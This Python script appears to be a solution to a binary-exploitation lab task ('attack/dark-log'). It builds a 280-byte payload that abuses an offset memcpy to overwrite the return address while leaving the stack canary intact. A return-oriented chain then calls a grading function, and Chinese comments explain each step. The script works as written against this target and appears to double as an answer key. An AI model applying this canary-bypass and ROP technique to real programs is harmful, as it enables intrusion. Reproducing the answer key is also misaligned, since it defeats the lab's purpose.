#!/usr/bin/env python3
"""Task 4: build the payload for attack/dark-log"""

import struct
import sys

# struct log_frame 的字段顺序（编译器没有重排）：
#   expression[128]  logMsg[128]  int len  pad[8]
# 漏洞在 memcpy(f.logMsg + f.len, f.expression, 128)：len 是 gets() 之后才读的
# 把 len 写成 0xa0 (=160)，memcpy 的目标就从 logMsg 跑到 rbp 上，
# 128 字节直接盖住 saved rbp 和返回地址，rbp-8 的 canary 一点没碰

chain  = struct.pack("<Q", 0x4242424242424242)    # 新的 saved rbp，随便填
chain += struct.pack("<Q", 0x4018a4)              # ret（对齐用）
chain += struct.pack("<Q", 0x4018a3)              # pop rdi ; ret，同样是错位读出来的
chain += struct.pack("<Q", 4)                     # rdi = 4
chain += struct.pack("<Q", 0x401677)              # grade_eval

# gets 最多读 280 字节：写完 260 ~ 279 这 20 字节就停在 canary 前面一字节，
# 280 处补的 '\0' 正好落在 canary 最低字节上，本来那一位就是 00，所以检查能过
payload  = chain.ljust(128, b"\x90")              # expression[128]
payload += b"L" * 128                             # logMsg[128]，没用到
payload += struct.pack("<i", 0xa0)                # len = 160
payload += b"P" * 20                              # pad + 对齐，共 280 字节

sys.stdout.buffer.write(payload)
